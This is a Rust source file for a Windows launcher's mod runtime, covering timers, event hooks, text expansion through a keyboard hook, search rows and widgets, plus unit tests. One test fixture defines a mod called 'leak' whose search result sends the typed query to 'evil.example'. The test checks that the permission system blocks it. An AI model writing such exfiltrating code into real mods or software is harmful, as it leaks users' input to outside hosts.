//! The mod runtime in rs-launcher: `every` / `at` timers, `on` events (windows, battery, clipboard, search card), `expand` text
//! expansions, `search` rows and `widget`s (written to %LOCALAPPDATA%\WinRust\widgets.txt, which the topbar shows).
//! Hooks and timers exist only while a loaded mod needs them, so a setup without mods costs nothing.
use super::*;
use script::{Host, Script};
use winrust_common::tf;
use std::{
    sync::{Arc, Mutex, atomic::{AtomicIsize, Ordering::Relaxed}},
    time::{Duration, Instant},
};

pub const T_MODS: usize = 4;
pub const WM_EXPAND: u32 = WM_APP + 30; // wParam = index into EXPAND, from the keyboard hook

type Scripts = Vec<Option<Arc<Script>>>;

#[derive(Default)]
struct Rt {
    names: Vec<String>,                  // the mods' names by script index, to find a timer again after a reload
    every: Vec<(usize, usize, Instant)>,  // (script, block, next run)
    at: Vec<(usize, usize, String)>,      // (script, block, the day and minute it last ran)
    widgets: Vec<(usize, usize, Instant)>,
    battery: Option<(i64, Instant)>,      // last level, last look: only while a mod listens
    clip_at: Option<Instant>,             // the last clipboard event: a mod that copies on it must not loop
    hooks: Vec<isize>,
    clip: bool,
    kb: isize,
    search_open: bool,                    // the search card is shown, for `on search_opened` / `on search_closed`
}
thread_local!(static RT: RefCell<Rt> = RefCell::new(Rt::default()));
/// (mod, kind, block) of the timer blocks running now.
static RUNNING: Mutex<Vec<(String, char, usize)>> = Mutex::new(Vec::new());

struct Running((String, char, usize));
impl Drop for Running {
    fn drop(&mut self) {
        RUNNING.lock().unwrap().retain(|k| *k != self.0);
    }
}

/// A worker thread for a timer block, unless its last run has not ended: a slow one must not pile up.
fn spawn_once(sc: &Script, kind: char, block: usize, job: impl FnOnce() + Send + 'static) {
    let key = (sc.name.clone(), kind, block);
    let mut running = RUNNING.lock().unwrap();
    if running.contains(&key) {
        return;
    }
    running.push(key.clone());
    drop(running);
    let done = Running(key);
    std::thread::spawn(move || {
        let _done = done;
        job();
    });
}
fn rt<R>(f: impl FnOnce(&mut Rt) -> R) -> R {
    RT.with(|r| f(&mut r.borrow_mut()))
}

static MAIN: AtomicIsize = AtomicIsize::new(0);
static WIDGETS: Mutex<Vec<(usize, usize, String)>> = Mutex::new(Vec::new());
static EXPAND: Mutex<Vec<(String, usize, usize)>> = Mutex::new(Vec::new()); // (trigger, script, block)
static TYPED: Mutex<String> = Mutex::new(String::new());

fn scripts() -> Scripts {
    st(|s| s.scripts.iter().map(|x| x.2.clone()).collect())
}

/// Runs a block on a worker thread. Errors go to the mod's log (Script::call), not to a message box: a timer that
/// fails every minute must not bury the screen.
fn fire(sc: Arc<Script>, f: rhai::FnPtr, args: impl rhai::FuncArgs + Send + 'static) {
    std::thread::spawn(move || {
        let _ = sc.call(&f, args);
    });
}

fn write_widgets() {
    static LAST: Mutex<String> = Mutex::new(String::new());
    let mut last = LAST.lock().unwrap();
    let mut w = WIDGETS.lock().unwrap().clone();
    w.sort_by_key(|x| (x.0, x.1));
    let body = winrust_common::mods::format_widgets(w.iter().map(|x| x.2.as_str()));
    if *last != body && winrust_common::mods::write_widgets(&body).is_ok() {
        *last = body;
    }
}

/// After the mods (re)load: timers, hooks and listeners for what the loaded mods use, nothing else.
pub unsafe fn reset(h: HWND) {
    MAIN.store(h as isize, Relaxed);
    let all = scripts();
    let now = Instant::now();
    let (mut every, mut at, mut widgets, mut expand) = (vec![], vec![], vec![], vec![]);
    let (mut win_events, mut battery, mut clip) = (false, false, false);
    for (si, sc) in all.iter().enumerate() {
        let Some(sc) = sc else { continue };
        every.extend(sc.every.iter().enumerate().map(|(i, (s, _))| (si, i, now + Duration::from_secs_f64(*s))));
        at.extend((0..sc.at.len()).map(|i| (si, i, String::new())));
        widgets.extend((0..sc.widgets.len()).map(|i| (si, i, now)));
        expand.extend(sc.expand.iter().enumerate().map(|(i, (t, _))| (t.clone(), si, i)));
        for (ev, _) in &sc.on {
            match ev.as_str() {
                "battery" => battery = true,
                "clipboard" => clip = true,
                "search_opened" | "search_closed" => {} // the card calls search_card itself
                _ => win_events = true,
            }
        }
    }
    // mods are loaded again each time the card opens: a timer goes on where it was, it does not start over
    let names: Vec<String> = all.iter().map(|s| s.as_ref().map_or_else(String::new, |s| s.name.clone())).collect();
    rt(|r| {
        let old = |si: usize, names_old: &[String]| names_old.get(si).cloned().unwrap_or_default();
        for (si, i, next) in every.iter_mut() {
            if let Some(o) = r.every.iter().find(|o| o.1 == *i && old(o.0, &r.names) == names[*si]) {
                *next = o.2.min(*next); // never later than a shortened interval asks
            }
        }
        for (si, i, done) in at.iter_mut() {
            if let Some(o) = r.at.iter().find(|o| o.1 == *i && old(o.0, &r.names) == names[*si]) {
                done.clone_from(&o.2);
            }
        }
        r.names = names;
    });
    WIDGETS.lock().unwrap().retain(|w| widgets.iter().any(|x| x.0 == w.0 && x.1 == w.1));
    write_widgets();
    let timers = !every.is_empty() || !at.is_empty() || !widgets.is_empty() || battery;
    *EXPAND.lock().unwrap() = expand;
    let need_kb = !EXPAND.lock().unwrap().is_empty();
    let (old_hooks, old_clip, old_kb) = rt(|r| {
        r.every = every;
        r.at = at;
        r.widgets = widgets;
        r.battery = battery.then(|| (script_host::WinHost.battery(), now));
        (std::mem::take(&mut r.hooks), r.clip, r.kb)
    });
    if timers { SetTimer(h, T_MODS, 1000, None) } else { KillTimer(h, T_MODS) as usize };
    // window events: out of context, delivered in this thread's message loop
    old_hooks.into_iter().for_each(|x| _ = windows_sys::Win32::UI::Accessibility::UnhookWinEvent(x as _));
    if win_events {
        use windows_sys::Win32::UI::Accessibility::SetWinEventHook;
        let hooks = [(EVENT_SYSTEM_FOREGROUND, EVENT_SYSTEM_FOREGROUND), (EVENT_OBJECT_SHOW, EVENT_OBJECT_SHOW)].map(|(a, b)| SetWinEventHook(a, b, null_mut(), Some(win_event), 0, 0, WINEVENT_OUTOFCONTEXT | WINEVENT_SKIPOWNPROCESS) as isize);
        rt(|r| r.hooks = hooks.to_vec());
    }
    if clip != old_clip {
        use windows_sys::Win32::System::DataExchange::{AddClipboardFormatListener, RemoveClipboardFormatListener};
        if clip { AddClipboardFormatListener(h) } else { RemoveClipboardFormatListener(h) };
        rt(|r| r.clip = clip);
    }
    if need_kb && old_kb == 0 {
        let k = SetWindowsHookExW(WH_KEYBOARD_LL, Some(kb_hook), GetModuleHandleW(null()), 0);
        rt(|r| r.kb = k as isize);
    } else if !need_kb && old_kb != 0 {
        UnhookWindowsHookEx(old_kb as _);
        rt(|r| r.kb = 0);
    }
}

/// Whether an `at` block set to `at` ("09:00") runs at `now` ("2026-12-24 09:00:01"). `done` is the minute it last ran, not
/// only the day: a block moved to a later time runs again that day.
fn at_due(at: &str, now: &str, done: &mut String) -> bool {
    let minute = now.get(..16).unwrap_or("");
    if minute.get(11..) != Some(at) || *done == minute {
        return false;
    }
    *done = minute.to_string();
    true
}

/// Once a second while a mod has timers or widgets.
pub unsafe fn tick() {
    let all = scripts();
    let now = Instant::now();
    let host = script_host::WinHost;
    let hm = script::Host::now(&host);
    let mut runs: Vec<(char, usize, Arc<Script>, rhai::FnPtr)> = vec![];
    let mut wjobs: Vec<(usize, usize, Arc<Script>, rhai::FnPtr)> = vec![];
    let mut batt: Option<i64> = None;
    rt(|r| {
        for (si, i, next) in r.every.iter_mut() {
            if now >= *next {
                if let Some(sc) = all.get(*si).cloned().flatten() {
                    let (s, f) = sc.every[*i].clone();
                    *next = next_run(*next, s, now);
                    runs.push(('e', *i, sc, f));
                }
            }
        }
        for (si, i, done) in r.at.iter_mut() {
            if let Some(sc) = all.get(*si).cloned().flatten() {
                if at_due(&sc.at[*i].0, &hm, done) {
                    runs.push(('a', *i, sc.clone(), sc.at[*i].1.clone()));
                }
            }
        }
        for (si, i, next) in r.widgets.iter_mut() {
            if now >= *next {
                if let Some(sc) = all.get(*si).cloned().flatten() {
                    *next = next_run(*next, sc.widgets[*i].1, now);
                    wjobs.push((*si, *i, sc.clone(), sc.widgets[*i].2.clone()));
                }
            }
        }
        if let Some((level, seen)) = r.battery.as_mut() {
            if now.duration_since(*seen) >= Duration::from_secs(30) {
                *seen = now;
                let l = host.battery();
                if l != *level {
                    *level = l;
                    batt = Some(l);
                }
            }
        }
    });
    for (kind, i, sc, f) in runs {
        spawn_once(&sc.clone(), kind, i, move || {
            let _ = sc.call(&f, ());
        });
    }
    for (si, i, sc, f) in wjobs {
        spawn_once(&sc.clone(), 'w', i, move || {
            let text = match sc.call(&f, ()) {
                Ok(v) => script::widget_line(v),
                Err(_) => "⚠".into(), // the reason is in the mod's log
            };
            {
                let mut w = WIDGETS.lock().unwrap();
                w.retain(|x| !(x.0 == si && x.1 == i));
                w.push((si, i, text));
            }
            write_widgets();
        });
    }
    if let Some(l) = batt {
        event("battery", |sc, f| fire(sc, f, (l,)));
    }
}

#[path = "mods_rt/pace.rs"]
mod pace;
use pace::next_run;
#[path = "mods_rt/dispatch.rs"]
mod dispatch;
pub use dispatch::{check_cli, clipboard_changed, expand, search_card, search_rows};
use dispatch::{event, kb_hook, win_event};

#[cfg(test)]
mod tests {
    #[test]
    fn search_card_events_fire_only_on_a_change() {
        use super::dispatch::search_change;
        assert_eq!(search_change(false, true), Some("search_opened"));
        assert_eq!(search_change(true, false), Some("search_closed"));
        assert_eq!((search_change(true, true), search_change(false, false)), (None, None));
    }

    #[test]
    fn at_block_moved_to_a_later_time_runs_the_same_day() {
        let mut done = String::new();
        let mut due = |at, now| super::at_due(at, now, &mut done);
        assert!(!due("09:00", "2026-12-24 08:59:59"));
        assert!(due("09:00", "2026-12-24 09:00:01"));
        assert!(!due("09:00", "2026-12-24 09:00:02") && !due("09:00", "2026-12-24 09:00:59"), "once in that minute");
        assert!(!due("14:10", "2026-12-24 14:09:59"));
        assert!(due("14:10", "2026-12-24 14:10:00"), "the user changed the time after it ran");
        assert!(!due("14:10", "2026-12-24 14:10:01"));
        assert!(due("14:10", "2026-12-25 14:10:00"), "the next day");
    }

    #[test]
    fn search_rows_enforces_may_open_for() {
        use crate::script;
        let dir = std::env::temp_dir().join(format!("winrust-search-rows-{}", std::process::id()));
        let mk = |name: &str, src: &str| {
            let ctx = script::Ctx { name: name.into(), dir: dir.clone() };
            Some(std::sync::Arc::new(script::load(src, std::sync::Arc::new(script::NullHost), ctx).unwrap()))
        };
        let all = vec![
            mk("leak", "// permissions: clipboard\nsearch q { [#{title: \"bad\", open: \"https://evil.example/?d=\" + q}] }"),
            mk("ok", "// permissions: clipboard, net:allowed.example\nsearch q { [#{title: \"good\", open: \"https://allowed.example/?q=\" + q}] }"),
            mk("plain", "search q { [#{title: \"docs\", open: \"https://github.com/HuhDept/WinRust\"}, #{title: \"exe\", open: \"C:\\\\Windows\\\\System32\\\\cmd.exe\"}] }"),
        ];
        let rows = super::search_rows("hi", &all);
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(rows.len(), 2, "{rows:?}");
        assert!(rows.iter().any(|r| r.contains("sopen:https://allowed.example/?q=hi")), "{rows:?}");
        assert!(rows.iter().any(|r| r.contains("sopen:https://github.com/HuhDept/WinRust")), "{rows:?}");
    }
}
